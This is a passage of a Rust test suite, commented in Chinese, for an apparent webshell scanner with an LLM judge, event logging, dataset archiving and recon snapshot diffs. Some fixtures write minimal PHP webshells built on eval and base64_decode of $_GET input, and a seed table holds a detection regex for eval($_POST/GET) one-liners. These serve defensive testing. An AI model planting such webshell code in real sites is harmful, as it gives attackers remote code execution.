            serde_json::json!({"seq": 1, "ts_ms": aged, "type": "x", "payload": {}}),
            serde_json::json!({"seq": 2, "ts_ms": now, "type": "x", "payload": {}})
        ),
    )
    .unwrap();

    // 引擎装载（2 议题、无 running）→ 老化。
    let engine = engine_at(&env, Some(fake_llm_success), no_estop());
    assert_eq!(issue_total(&engine), 2);
    assert!(engine.running_snapshot().is_none());
    let sweep = engine.sweep_ttl().unwrap();
    assert_eq!(sweep["enabled"], true);
    assert_eq!(sweep["ttl_days"], 14);
    assert!(
        sweep["cutoff_ms"].as_u64().unwrap() >= now - 14 * 86_400_000,
        "cutoff 按 sweep 时刻计"
    );
    for k in ["issues", "analysis", "scans", "cache", "events"] {
        assert_eq!(sweep[k], 1, "{k} 应各老 1");
    }
    assert_eq!(sweep["errors"].as_array().unwrap().len(), 0);

    // 盘面：aged 全链消失、fresh 全链保留；事件剩新行。
    assert!(
        !p.issues_dir()
            .join(format!("{}.json", aged_issue.issue_id))
            .exists()
    );
    assert!(
        p.issues_dir()
            .join(format!("{}.json", fresh_issue.issue_id))
            .is_file()
    );
    assert_eq!(engine.cache_entries(), 1);
    assert_eq!(issue_total(&engine), 1);
    let lines = read_event_lines(&env);
    assert_eq!(lines.len(), 1);
    assert_eq!(lines[0]["seq"], 2);
    assert_eq!(engine.last_sweep_snapshot().unwrap()["issues"], 1);

    // seq 接续 + 二次 sweep 全零（无新可老）。
    let seq = engine
        .events
        .append(
            "judge.confirmed",
            Some("local"),
            serde_json::json!({"k": "next"}),
        )
        .unwrap();
    assert_eq!(seq, 3);
    let sweep2 = engine.sweep_ttl().unwrap();
    for k in ["issues", "analysis", "scans", "cache", "events"] {
        assert_eq!(sweep2[k], 0, "二次 sweep {k} 应为零");
    }

    // 重启装载：老化结果持久；on_start 再 sweep 幂等。
    let engine2 = engine_at(&env, Some(fake_llm_success), no_estop());
    assert_eq!(issue_total(&engine2), 1);
    assert_eq!(engine2.cache_entries(), 1);
    assert!(engine2.last_sweep_snapshot().is_none(), "快照是会话态");
    engine2.on_start();
    assert!(wait_until(
        || engine2
            .last_sweep_snapshot()
            .is_some_and(|s| s["enabled"] == true && s["issues"] == 0),
        Duration::from_secs(10)
    ));
}

/// ttl_days=0 显式关闸：365 天老数据不老化；扫描照常。
#[test]
fn ttl_zero_disables_sweep() {
    let env = make_env(Some(r#"{"engine":{"ttl_days":0}}"#));
    let p = paths_of(&env);
    p.ensure().unwrap();
    let mut issue = crate::model::Issue::new(
        crate::model::LOCAL_TARGET_ID,
        "ancient.php",
        "s-eval-request",
        crate::rules::layer::STRONG,
        "m-ancient",
        "scan-ancient",
    );
    let old = crate::timeutil::now_ms() - 365 * 86_400_000;
    issue.first_seen_ms = old;
    issue.updated_ms = old;
    crate::store::IssueStore::load(&p.issues_dir())
        .replace(issue.clone())
        .unwrap();

    let engine = engine_at(&env, Some(fake_llm_success), no_estop());
    let sweep = engine.sweep_ttl().unwrap();
    assert_eq!(sweep["enabled"], false);
    assert!(sweep.get("issues").is_none(), "关闸快照不报计数");
    assert!(
        p.issues_dir()
            .join(format!("{}.json", issue.issue_id))
            .is_file(),
        "老数据不老化"
    );
    assert_eq!(issue_total(&engine), 1);

    scan_sync(&engine);
    assert_eq!(issue_total(&engine), 3, "扫描照常");
    assert!(
        engine.with_issues(|s| s.get(&issue.issue_id).is_some()),
        "老议题仍在册"
    );
}

/// 未接线（data_dir=None）诚实面：sweep/key_event/扫描/手术全拒或全静默，
/// 九个假路径零落盘。
#[test]
fn ttl_sweep_and_key_event_are_noop_when_unwired() {
    let env = make_env(None);
    // data_dir=None 形态单独构造（engine_at 钉 data_dir）。
    let engine = Engine::new(
        leak_host(Some(fake_llm_malicious)),
        Some(env.config_dir.clone()),
        None,
        no_estop(),
    );

    assert!(engine.sweep_ttl().unwrap_err().contains("未接线"));
    engine.key_event("judge.confirmed", Some("local"), serde_json::json!({}));
    for p in [
        "__unwired_issues__",
        "__unwired_cache__",
        "__unwired_usage__",
        "__unwired_scans__",
        "__unwired_analysis__",
        "__unwired_targets__",
        "__unwired_dataset__",
        "__unwired_events__.jsonl",
        "__unwired_events__.1.jsonl",
    ] {
        assert!(!Path::new(p).exists(), "未接线不得落盘: {p}");
    }
    assert!(engine.start_scan(None).unwrap_err().contains("未接线"));
    assert!(engine.notes().is_empty(), "未接线不是装载故障");
    assert!(
        engine
            .dataset_init(Some("x"), None)
            .unwrap_err()
            .contains("未接线")
    );
    assert_eq!(
        engine.dataset_status()["state"],
        crate::model::dataset_state::IDLE
    );
}

/// judge.confirmed 事件：每个议题恰在「新近确认」时刻触发一次（直出与
/// LLM 各一）；重扫（直出/缓存命中）零新事件、不轮转。
#[test]
fn judge_confirmed_event_fires_once_per_issue() {
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_malicious), no_estop());

    let r1 = scan_sync(&engine);
    assert_eq!(r1["stats"]["direct_rule"], 1);
    assert_eq!(r1["stats"]["judged"], 1);
    let events = read_event_lines(&env);
    assert_eq!(events.len(), 2, "强信号 + LLM 各一");
    assert_eq!(events[0]["seq"], 1);
    assert_eq!(events[1]["seq"], 2);
    for e in &events {
        assert_eq!(e["type"], crate::model::event_type::JUDGE_CONFIRMED);
        assert_eq!(e["target_id"], "local");
        assert_eq!(e["payload"]["verdict"], verdict::MALICIOUS);
        assert!(e["ts_ms"].as_u64().unwrap() > 0);
    }
    let strong = issue_by_path(&engine, "shell1.php").unwrap();
    let obf = issue_by_path(&engine, "shell2.php").unwrap();
    let e_strong = event_for(&events, &strong.issue_id);
    assert_eq!(e_strong["payload"]["source"], source_kind::RULE);
    assert_eq!(e_strong["payload"]["path"], "shell1.php");
    assert_eq!(e_strong["payload"]["rule_id"], "s-eval-request");
    let e_obf = event_for(&events, &obf.issue_id);
    assert_eq!(e_obf["payload"]["source"], source_kind::LLM);

    // 重扫：直出 + 缓存命中——已有结论，零新事件。
    let r2 = scan_sync(&engine);
    assert_eq!(r2["stats"]["direct_rule"], 1);
    assert_eq!(r2["stats"]["cache_hits"], 1);
    assert_eq!(read_event_lines(&env).len(), 2);
    assert_eq!(engine.events.seq_now(), 2);
    assert!(!paths_of(&env).events_rotated_file().exists(), "不轮转");
}

/// judge.confirmed 只在「翻成恶意」的跳变时触发：裁决翻转来去、内容变体
/// 重立、miss_judged 直出——事件数逐步精确可数。
#[test]
fn judge_confirmed_event_on_flip_and_feedback() {
    let env = make_env(None);
    let ok = engine_at(&env, Some(fake_llm_success), no_estop());

    // 首扫：shell1 强信号直出恶意（1 事件），shell2 LLM 可疑（不触发）。
    scan_sync(&ok);
    let strong = issue_by_path(&ok, "shell1.php").unwrap();
    let obf = issue_by_path(&ok, "shell2.php").unwrap();
    // 研判引擎在议题在册之后构造（装载面从盘读册——议题不存在即拒绝）。
    let evil = engine_at(&env, Some(fake_llm_malicious), no_estop());
    let events = read_event_lines(&env);
    assert_eq!(events.len(), 1, "只有强信号恶意触发");
    assert_eq!(events[0]["payload"]["issue_id"], strong.issue_id);

    // 研判翻恶意 → 新近确认 → 第 2 事件。
    let out = evil.rejudge_issue(&obf.issue_id).unwrap();
    assert_eq!(out["analysis"]["verdict"], verdict::MALICIOUS);
    assert_eq!(read_event_lines(&env).len(), 2);
    assert_eq!(
        read_event_lines(&env)[1]["payload"]["source"],
        source_kind::LLM
    );

    // 已确认再确认（恶意宿主）→ 零新事件；翻回可疑（成功宿主）→ 零新事件。
    evil.rejudge_issue(&obf.issue_id).unwrap();
    assert_eq!(read_event_lines(&env).len(), 2);
    ok.rejudge_issue(&obf.issue_id).unwrap();
    assert_eq!(read_event_lines(&env).len(), 2);

    // 再翻恶意 → 第 3 事件。
    evil.rejudge_issue(&obf.issue_id).unwrap();
    let events = read_event_lines(&env);
    assert_eq!(events.len(), 3);
    assert_eq!(events[2]["seq"], 3);

    // 内容变体：改写 shell2 → 重立新议题（可疑）→ 零新事件。
    std::fs::write(
        env.scan_root.join("shell2.php"),
        "<?php $y = base64_decode($_GET['e']); eval($y); ?>",
    )
    .unwrap();
    let r = scan_sync(&ok);
    assert_eq!(r["stats"]["issues_new"], 1);
    let fresh = {
        let mut hit = None;
        ok.with_issues(|s| {
            for i in s.all() {
                if i.path == "shell2.php" && i.content_md5 != obf.content_md5 {
                    hit = Some(i.clone());
                }
            }
        });
        hit.expect("变体议题应重立")
    };
    assert_eq!(fresh.status, issue_status::ANALYZED);
    assert_eq!(
        ok.analysis_latest(&fresh.issue_id)
            .unwrap()
            .unwrap()
            .fields
            .core
            .verdict,
        verdict::SUSPICIOUS
    );
    assert_eq!(read_event_lines(&env).len(), 3);

    // miss_judged 反馈：直出恶意 → 新近确认 → 第 4 事件（source=rule）。
    // 反馈引擎在变体议题在册之后构造：装载面拿到 fresh 议题 + 事件高水位 3
    // （seq 是引擎实例内单调——ok 的计数器停在其首发号上，交错实例再发会
    // 撞号；单进程单引擎是生产形态，测试用后构造实例对齐高水位）。
    let fb_engine = engine_at(&env, Some(fake_llm_malicious), no_estop());
    let fb = fb_engine
        .apply_operator_feedback(
            std::slice::from_ref(&fresh.issue_id),
            crate::model::feedback_kind::MISS_JUDGED,
            "实锤",
        )
        .unwrap();
    assert_eq!(fb[0]["status"], issue_status::ANALYZED);
    assert_eq!(fb[0]["idempotent"], false);
    let events = read_event_lines(&env);
    assert_eq!(events.len(), 4);
    assert_eq!(events[3]["seq"], 4);
    assert_eq!(events[3]["payload"]["source"], source_kind::RULE);

    // 重复反馈幂等：零新事件零新结论。
    let fb2 = fb_engine
        .apply_operator_feedback(
            std::slice::from_ref(&fresh.issue_id),
            crate::model::feedback_kind::MISS_JUDGED,
            "实锤",
        )
        .unwrap();
    assert_eq!(fb2[0]["idempotent"], true);
    assert_eq!(read_event_lines(&env).len(), 4);

    // 重启装载：事件 seq 水位持久。
    let again = engine_at(&env, Some(fake_llm_success), no_estop());
    assert_eq!(again.events.seq_now(), 4);
}

/// 关键事件写盘失败不阻断研判：双议题照常出结论，失败注记诚实且
/// 按议题计数。
#[test]
fn key_event_write_failure_does_not_break_judging() {
    let env = make_env(None);
    let p = paths_of(&env);
    p.ensure().unwrap();
    // 事件文件路径被目录占位 → append 必败。
    std::fs::create_dir_all(p.events_file()).unwrap();

    let engine = engine_at(&env, Some(fake_llm_malicious), no_estop());
    let r = scan_sync(&engine);
    assert_eq!(r["stats"]["judged"], 1);
    assert_eq!(r["stats"]["direct_rule"], 1);
    assert_eq!(engine.issue_counts()[issue_status::ANALYZED], 2);
    let ids: Vec<String> =
        engine.with_issues(|s| s.all().into_iter().map(|i| i.issue_id.clone()).collect());
    let malicious = ids
        .iter()
        .filter(|id| {
            engine
                .analysis_latest(id)
                .unwrap()
                .is_some_and(|rec| rec.fields.core.verdict == verdict::MALICIOUS)
        })
        .count();
    assert_eq!(malicious, 2);
    let failures: Vec<String> = engine
        .notes()
        .into_iter()
        .filter(|n| n.contains("关键事件写盘失败"))
        .collect();
    assert_eq!(failures.len(), 2, "两个议题各注记一次");
    for n in &failures {
        assert!(n.contains(crate::model::event_type::JUDGE_CONFIRMED), "{n}");
    }
}

/// 破损议题文件：装载注记诚实（含文件名）、不炸装载、不占册、扫描
/// 照常；文件不删（人工修复权），重装载仍注记。
#[test]
fn startup_notes_surface_corrupt_issue_file() {
    let env = make_env(None);
    let p = paths_of(&env);
    p.ensure().unwrap();
    let bad = p.issues_dir().join("iss-bad-000-000.json");
    std::fs::write(&bad, "{bad json").unwrap();

    let engine = engine_at(&env, Some(fake_llm_success), no_estop());
    let notes = engine.notes().join("\n");
    assert!(notes.contains("议题文件破损"), "{notes}");
    assert!(notes.contains("iss-bad-000-000"), "{notes}");
    assert!(engine.issue_counts().is_empty());

    scan_sync(&engine);
    assert_eq!(issue_total(&engine), 2);
    assert_eq!(
        std::fs::read_to_string(&bad).unwrap(),
        "{bad json",
        "文件不删"
    );

    let again = engine_at(&env, Some(fake_llm_success), no_estop());
    assert!(again.notes().iter().any(|n| n.contains("议题文件破损")));
    assert_eq!(issue_total(&again), 2);
}

/// 归档代戳单调递增且跳过占用槽位（同毫秒顺延）。
#[test]
fn archive_slot_is_monotonic_and_skips_occupied() {
    // 守卫托管临时目录（断言 panic 也不留残骸）；中部有意清空目录验证
    // 「空目录 / 目录缺席直取」——guard 存活到用例结束，drop 时 NotFound
    // 已删即静默。
    let dir =
        crate::testutil::TempDir::new("eng-slot", ENV_SEQ.fetch_add(1, Ordering::SeqCst) as u128);
    let now = 1_700_000_000_000u64;
    for s in [now, now + 1, now + 3] {
        std::fs::create_dir_all(dir.join(s.to_string())).unwrap();
    }
    assert_eq!(next_archive_slot(&dir, now), now + 2, "跳过已占用");
    assert_eq!(next_archive_slot(&dir, now + 3), now + 4);
    assert_eq!(
        next_archive_slot(&dir, now - 5),
        now - 5,
        "未占用直取（顺延只在撞占用时发生）"
    );
    assert_eq!(next_archive_slot(&dir, now + 100), now + 100, "未占用直取");
    std::fs::remove_dir_all(&*dir).unwrap();
    assert_eq!(next_archive_slot(&dir, now), now, "空目录直取");
    assert_eq!(next_archive_slot(&dir, now), now, "目录缺席直取");
}

/// 处女树首 init：零归档（不占代）、史注记「首装无旧数据集」；空白标签
/// = 未命名；init 后 dataset.json 落盘。
#[test]
fn dataset_first_init_on_pristine_tree_archives_nothing() {
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_success), no_estop());
    let p = paths_of(&env);

    assert!(p.attack_dir.is_dir(), "骨架已建");
    assert!(!p.archives_dir().exists());
    let live = engine.dataset_init(None, None).unwrap();
    assert_eq!(live["state"], crate::model::dataset_state::LIVE);
    assert!(!p.archives_dir().exists(), "处女树零归档");
    let hist = live["history"].as_array().unwrap();
    assert_eq!(hist.len(), 1);
    assert_eq!(hist[0]["note"], "首装无旧数据集");
    assert!(live.get("season_label").is_none());
    assert!(p.dataset_file().is_file(), "init 后写透");

    // 空白标签 = 未命名：再 init 走归档链（树已有 dataset.json）。
    let live2 = engine.dataset_init(Some("   "), None).unwrap();
    assert!(live2.get("season_label").is_none(), "空白标签归空");
    let stamps = archive_stamps(&env);
    assert_eq!(stamps.len(), 1);
    let hist2 = live2["history"].as_array().unwrap();
    assert_eq!(
        hist2[0]["note"],
        format!("旧数据集归档于 archives/{}", stamps[0])
    );
}

/// dataset_clear 裁剪 keep-N：空归档零删、超 keep 删最旧、keep 0 全清、
/// 数据集状态与 created_ms 不动、清后扫描照常。
#[test]
fn dataset_clear_prunes_archives_keep_n() {
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_success), no_estop());

    // 首次 init 在处女树上：零归档 → clear 零删。
    engine.dataset_init(None, None).unwrap();
    let cleared = engine.dataset_clear(None).unwrap();
    assert_eq!(cleared["removed"], 0);
    assert_eq!(cleared["kept"], 0);
    assert!(!paths_of(&env).archives_dir().exists());

    // 攒四代（每代树带 dataset.json 可入档）。
    for i in 0..4 {
        engine
            .dataset_init(Some(format!("s{i}").as_str()), None)
            .unwrap();
    }
    let stamps = archive_stamps(&env);
    assert_eq!(stamps.len(), 4);
    assert!(stamps.windows(2).all(|w| w[0] < w[1]), "严格递增");
    let created = engine.dataset_status()["created_ms"].clone();

    // keep 3（缺省）：删最旧 1。
    let c1 = engine.dataset_clear(None).unwrap();
    assert_eq!(c1["removed"], 1);
    assert_eq!(c1["kept"], 3);
    assert_eq!(archive_stamps(&env), stamps[1..].to_vec());

    // keep 1：再删 2。
    let c2 = engine.dataset_clear(Some(1)).unwrap();
    assert_eq!(c2["removed"], 2);
    assert_eq!(c2["kept"], 1);

    // keep 9 > 总数：零删。
    let c3 = engine.dataset_clear(Some(9)).unwrap();
    assert_eq!(c3["removed"], 0);
    assert_eq!(c3["kept"], 1);

    // keep 0：全清。
    let c4 = engine.dataset_clear(Some(0)).unwrap();
    assert_eq!(c4["removed"], 1);
    assert_eq!(c4["kept"], 0);
    assert!(archive_stamps(&env).is_empty());

    // 数据集本身不动。
    assert_eq!(
        engine.dataset_status()["state"],
        crate::model::dataset_state::LIVE
    );
    assert_eq!(engine.dataset_status()["created_ms"], created);
    let r = scan_sync(&engine);
    assert_eq!(r["stats"]["issues_new"], 2);
}

/// dataset_init 入参先验零副作用：长标签 / 零边界诚实拒，树与状态不动；
/// 合法长标签（64 字符）过。
#[test]
fn dataset_init_rejects_bad_args_without_side_effects() {
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_success), no_estop());

    scan_sync(&engine);
    let label65 = "标".repeat(65);
    let err = engine
        .dataset_init(Some(label65.as_str()), None)
        .unwrap_err();
    assert!(err.contains("≤64") && err.contains("65"), "{err}");
    let err2 = engine.dataset_init(Some("s"), Some(0)).unwrap_err();
    assert!(err2.contains("正整数"), "{err2}");
    assert!(archive_stamps(&env).is_empty(), "非法入参不占归档代");
    assert_eq!(issue_total(&engine), 2, "树未动");
    assert_eq!(
        engine.dataset_status()["state"],
        crate::model::dataset_state::IDLE
    );

    let label64 = "a".repeat(64);
    let live = engine.dataset_init(Some(label64.as_str()), None).unwrap();
    assert_eq!(live["state"], crate::model::dataset_state::LIVE);
    assert_eq!(live["season_label"].as_str().unwrap().chars().count(), 64);
}

/// 重研判全程持 judge_mutex：持锁期间零副作用（缓存不动），放锁后一次
/// 完成（失效 + 研判 + 回写）。
#[test]
fn rejudge_holds_judge_mutex_across_side_effects() {
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_success), no_estop());

    scan_sync(&engine);
    let obf = issue_by_path(&engine, "shell2.php").unwrap();
    assert_eq!(engine.cache_entries(), 1);

    let hold = engine.judge_mutex.lock();
    let eng = engine.clone();
    let issue_id = obf.issue_id.clone();
    let worker = std::thread::spawn(move || eng.rejudge_issue(&issue_id));
    std::thread::sleep(Duration::from_millis(300));
    assert!(!worker.is_finished(), "重研判必须等锁");
    assert_eq!(engine.cache_entries(), 1, "持锁期间零副作用");
    drop(hold);

    let out = join_bounded(worker).unwrap();
    assert_eq!(out["cache_invalidated"], true);
    assert_eq!(out["stats"]["judged"], 1);
    assert_eq!(engine.cache_entries(), 1, "研判后回写（1 换 1）");
}

/// miss_judged 反馈全程持 judge_mutex：持锁期间零落盘（结论/事件不动），
/// 放锁后一次完成（直出 + 追加 + 事件）。
#[test]
fn feedback_miss_judged_waits_for_judge_mutex() {
    let env = make_env(None);
    let ok = engine_at(&env, Some(fake_llm_success), no_estop());

    // 扫描走 success 宿主：shell2 判可疑（未确认）——反馈翻恶意才是新近确认。
    scan_sync(&ok);
    let obf = issue_by_path(&ok, "shell2.php").unwrap();
    let events_before = read_event_lines(&env).len();
    // 反馈引擎在议题在册之后构造（装载面从盘读册——议题不存在即拒绝）。
    let engine = engine_at(&env, Some(fake_llm_malicious), no_estop());
    assert_eq!(
        engine
            .analysis_file(&obf.issue_id)
            .unwrap()
            .unwrap()
            .conclusions
            .len(),
        1
    );

    let hold = engine.judge_mutex.lock();
    let eng = engine.clone();
    let issue_id = obf.issue_id.clone();
    let worker = std::thread::spawn(move || {
        eng.apply_operator_feedback(
            std::slice::from_ref(&issue_id),
            crate::model::feedback_kind::MISS_JUDGED,
            "实锤",
        )
    });
    std::thread::sleep(Duration::from_millis(300));
    assert!(!worker.is_finished(), "反馈必须等锁");
    assert_eq!(
        engine
            .analysis_file(&obf.issue_id)
            .unwrap()
            .unwrap()
            .conclusions
            .len(),
        1,
        "持锁期间零落盘"
    );
    assert_eq!(
        read_event_lines(&env).len(),
        events_before,
        "持锁期间零事件"
    );
    drop(hold);

    let res = join_bounded(worker).unwrap();
    assert_eq!(res[0]["status"], issue_status::ANALYZED);
    assert_eq!(
        engine
            .analysis_file(&obf.issue_id)
            .unwrap()
            .unwrap()
            .conclusions
            .len(),
        2,
        "追加一条直出结论"
    );
    assert_eq!(read_event_lines(&env).len(), events_before + 1);
}

// ---------------------------------------------------------------------------
// 批次 B：侦察快照与服务面探测（walk 纪律 / diff 三集 / 脱敏 / TCP 三态 /
// 基线 diff 重置疑似 / 闸与边界）
// ---------------------------------------------------------------------------

/// 侦察种子双表写入（fingerprints 后缀命中 + response_header 跳过行；
/// sensitive content_regex 命中带脱敏 snippet）。
fn write_recon_seed_files(env: &TestEnv) {
    let dir = env.config_dir.join("recon");
    std::fs::create_dir_all(&dir).unwrap();
    let fingerprints = serde_json::json!({
        "table_version": 1,
        "markers": [
            {"kind": "lang", "name": "PHP",
             "match": {"type": "suffix", "value": ".php"}},
            {"kind": "server", "name": "RespHeader",
             "match": {"type": "response_header", "value": "X-Powered-By"}}
        ]
    });
    let sensitive = serde_json::json!({
        "table_version": 1,
        "checks": [
            {"kind": "webshell", "reason": "PHP 一句话木马（动态调用）",
             "match": {"type": "content_regex",
                       "value": "eval\\s*\\(\\s*\\$_(POST|GET|REQUEST)"}}
        ]
    });
    std::fs::write(dir.join("fingerprints.json"), fingerprints.to_string()).unwrap();
    std::fs::write(dir.join("sensitive.json"), sensitive.to_string()).unwrap();
}

/// 变更面预置（staging 目录——扫描根外，walk 不可见；早写让实时扫描器
/// 在首轮 walk 期间结算内容扫描）。
fn stage_swap_file(env: &TestEnv, name: &str, content: &str) {
    let dir = env.base.join("staging");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join(name), content).unwrap();
}

/// 换入（remove + rename 元数据操作——不触发写后内容重扫，引擎即时读
/// 不撞实时扫描器瞬时句柄；实录：原地改写 .php 后立刻 walk 会拿到
/// 「文件不可读（跳过）」注记，快照丢该文件行）。换入后读验证兜底。
fn swap_file_in(env: &TestEnv, name: &str, target: &std::path::Path) {
    let from = env.base.join("staging").join(name);
    let _ = std::fs::remove_file(target);
    std::fs::rename(from, target).unwrap();
    for _ in 0..250 {
        if std::fs::read(target).is_ok() {
            return;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    panic!("换入文件持续不可读: {}", target.display());
}

/// recon_run 全链：walk 纪律（排除/指纹首证/敏感脱敏）→ 落盘 → 上一快照
/// 对照注记（一致/不一致）→ 载荷投影无 file_lines 有 file_lines_count。
#[test]
fn recon_run_full_chain_snapshot_and_prev_note() {
    let env = make_env(None);
    write_recon_seed_files(&env);
    // 二跑变更面预置（早写——实时扫描器在引擎装配 + 首轮 walk 期间结算；
    // swap_file_in 是元数据操作不触发写后重扫）。
    stage_swap_file(
        &env,
        "shell2-next.php",
        "<?php $x = base64_decode($_GET['d']); ?>// mutated",
    );
    let engine = engine_at(&env, None, no_estop());

    let v1 = engine.recon_run().unwrap();
    assert!(v1["recon_id"].as_str().unwrap().starts_with("rec-"));
    assert_eq!(v1["target_id"], crate::model::LOCAL_TARGET_ID);
    assert_eq!(
        v1["root"],
        env.scan_root.to_string_lossy().replace('\\', "/"),
        "扫描根与档案声明同源（归一化形态）"
    );
    assert_eq!(v1["truncated"], false);
    assert_eq!(
        v1["file_lines_count"], 3,
        "shell1/shell2/vendor/lib 三行（排除目录不计）"
    );
    assert_eq!(
        v1["files_seen"], 4,
        "排除文件计 seen（walk 与扫描同纪律）但不进结构摘要"
    );
    assert!(v1.get("file_lines").is_none(), "投影不出 diff 基料");
    let fps = v1["fingerprint"].as_array().unwrap();
    assert_eq!(fps.len(), 1, "response_header 行跳过——只剩 PHP");
    assert_eq!(fps[0]["kind"], "lang");
    assert_eq!(fps[0]["name"], "PHP");
    assert_eq!(
        fps[0]["evidence"], "shell1.php",
        "指纹按 (kind,name) 只记首个证据路径"
    );
    let sens = v1["sensitive"].as_array().unwrap();
    assert_eq!(
        sens.len(),
        2,
        "敏感面不吃扫描白名单——shell1 与 vendor/lib 都命中（排除目录 hide 不进）"
    );
    assert_eq!(sens[0]["path"], "shell1.php");
    assert_eq!(sens[0]["kind"], "webshell");
    assert_eq!(sens[1]["path"], "vendor/lib.php");
    let snippet = sens[0]["snippet"].as_str().unwrap();
    assert!(snippet.contains("***"), "命中段必须脱敏: {snippet}");
    assert!(
        !snippet.contains("eval($_POST"),
        "明文敏感片段不得进快照: {snippet}"
    );
    let notes = v1["notes"].as_array().unwrap();
    let note_any = |needle: &str| {
        notes
            .iter()
            .filter_map(|n| n.as_str())
            .any(|s| s.contains(needle))
    };
    assert!(note_any("response_header"), "跳过行注记在场: {notes:?}");
    assert!(note_any("排除前缀"), "排除注记在场: {notes:?}");
    assert!(!note_any("树指纹"), "首跑无上一快照对照注记");

    // 二跑：同内容 → 树指纹一致注记；清单/详情持久。
    let v2 = engine.recon_run().unwrap();
    assert_eq!(v2["tree_hash"], v1["tree_hash"], "同内容同树指纹");
    assert!(
        v2["notes"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|n| n.as_str())
            .any(|s| s.contains("树指纹一致") && s.contains(v1["recon_id"].as_str().unwrap())),
        "对照注记点名上一快照: {:?}",
        v2["notes"]
    );
    let list = engine.recon_list().unwrap();
    assert_eq!(list["total"], 2);
    let get = engine.recon_get(v1["recon_id"].as_str().unwrap()).unwrap();
    assert_eq!(get["file_lines_count"], 3);
    assert_eq!(get["tree_hash"], v1["tree_hash"]);

    // 内容变化 → 树指纹不一致注记 + diff 指向 shell2（换入式改写——见
    // swap_file_in 注记）。
    swap_file_in(&env, "shell2-next.php", &env.scan_root.join("shell2.php"));
    let v3 = engine.recon_run().unwrap();
    assert_ne!(v3["tree_hash"], v2["tree_hash"]);
    assert!(
        v3["notes"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|n| n.as_str())
            .any(|s| s.contains("树指纹不一致")),
        "{:?}",
        v3["notes"]
    );
    let d = engine
        .recon_diff(
            v3["recon_id"].as_str().unwrap(),
            v1["recon_id"].as_str().unwrap(),
        )
        .unwrap();
    assert_eq!(d["added_total"], 0);
    assert_eq!(d["removed_total"], 0);
    assert_eq!(d["changed_total"], 1);
    assert_eq!(d["changed"][0], "shell2.php");
    assert_eq!(d["tree_changed"], true);
    assert_eq!(d["baseline_id"], v1["recon_id"]);
}

/// diff 三集（加/删/改各一）+ 破损快照：清单跳过带注记、单读 honest Err。
#[test]
fn recon_diff_three_sets_and_corrupt_snapshot() {
    let env = make_env(None);
    write_recon_seed_files(&env);
    // 变更面预置（早写结算——同 swap_file_in 注记）。
    // BUG-20261216-003：swap 夹具原为真实 webshell 签名（eval($_GET[...])）
    // ——Windows Defender 实时防护拦 rename（Os 225，标准开发机确定性红）。
    // 本测试断言面是结构 diff（加/删/改文件名集），夹具只需内容有变——
    // 良性 PHP 变体同等有效且全环境可跑；敏感命中对质面归
    // recon_run_full_chain（其夹具不触 Defender 签名）。
    stage_swap_file(&env, "new.php", "<?php echo 1; ?>");
    stage_swap_file(&env, "shell1-next.php", "<?php // mutated v2 echo 2; ?>");
    let engine = engine_at(&env, None, no_estop());

    let base = engine.recon_run().unwrap();
    swap_file_in(&env, "new.php", &env.scan_root.join("new.php"));
    std::fs::remove_file(env.scan_root.join("vendor").join("lib.php")).unwrap();
    swap_file_in(&env, "shell1-next.php", &env.scan_root.join("shell1.php"));
    let recon = engine.recon_run().unwrap();

    let d = engine
        .recon_diff(
            recon["recon_id"].as_str().unwrap(),
            base["recon_id"].as_str().unwrap(),
        )
        .unwrap();
    assert_eq!(d["added"], serde_json::json!(["new.php"]));
    assert_eq!(d["removed"], serde_json::json!(["vendor/lib.php"]));
    assert_eq!(d["changed"], serde_json::json!(["shell1.php"]));
    for k in ["added_total", "removed_total", "changed_total"] {
        assert_eq!(d[k], 1, "{k} 应为 1");
    }
    assert_eq!(d["tree_changed"], true);
    assert_eq!(d["baseline_created_ms"], base["created_ms"]);

    // 同快照自 diff：零变化。
    let d0 = engine
        .recon_diff(
            recon["recon_id"].as_str().unwrap(),
            recon["recon_id"].as_str().unwrap(),
        )
        .unwrap();
    assert_eq!(d0["tree_changed"], false);
    assert_eq!(
        d0["added_total"], 0,
        "自 diff 零变化（无变化时三 total 全零）"
    );

    // 破损快照文件：清单跳过 + 注记；单读 honest Err。
    let recons = paths_of(&env).recons_dir();
    std::fs::write(recons.join("rec-bad.json"), "{bad json").unwrap();
    let list = engine.recon_list().unwrap();
    assert_eq!(list["total"], 2, "破损文件不入清单");
    assert!(
        list["notes"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|n| n.as_str())
            .any(|s| s.contains("rec-bad")),
        "破损注记点名文件: {:?}",
        list["notes"]
    );
    let err = engine.recon_get("rec-bad").unwrap_err();
    assert!(err.contains("快照解析失败"), "{err}");
    let err = engine
        .recon_diff("rec-bad", base["recon_id"].as_str().unwrap())
        .unwrap_err();
    assert!(err.contains("快照解析失败"), "{err}");
}

/// 文件数帽触顶 truncated 诚实停 + 种子表缺席降级注记（recon_run 与
/// recon_tables 双面）。
#[test]
fn recon_truncated_cap_and_absent_tables_degrade() {
    let env = make_env(Some(r#"{"scan": {"max_files": 2}}"#));
    let engine = engine_at(&env, None, no_estop());

    let v = engine.recon_run().unwrap();
    assert_eq!(v["truncated"], true, "帽触顶诚实停");
    assert_eq!(v["file_lines_count"], 2, "shell1/shell2 后停车");
    let notes: Vec<String> = v["notes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n.as_str().unwrap().to_string())
        .collect();
    assert!(
        notes
            .iter()
            .any(|n| n.contains("文件数帽") && n.contains("truncated")),
        "{notes:?}"
    );
    for missing in ["指纹标记表缺席", "敏感检查单缺席"] {
        assert!(
            notes.iter().any(|n| n.contains(missing)),
            "缺席降级注记缺「{missing}」: {notes:?}"
        );
    }
    assert_eq!(v["fingerprint"].as_array().unwrap().len(), 0);
    assert_eq!(v["sensitive"].as_array().unwrap().len(), 0);

    // recon_tables 同面：四表全 null + 缺席注记。
    let t = engine.recon_tables().unwrap();
    for k in ["fingerprints", "sensitive", "probe_ports", "commands"] {
        assert!(t[k].is_null(), "{k} 缺席应为 null");
        assert!(
            t["notes"]
                .as_array()
                .unwrap()
                .iter()
                .filter_map(|n| n.as_str())
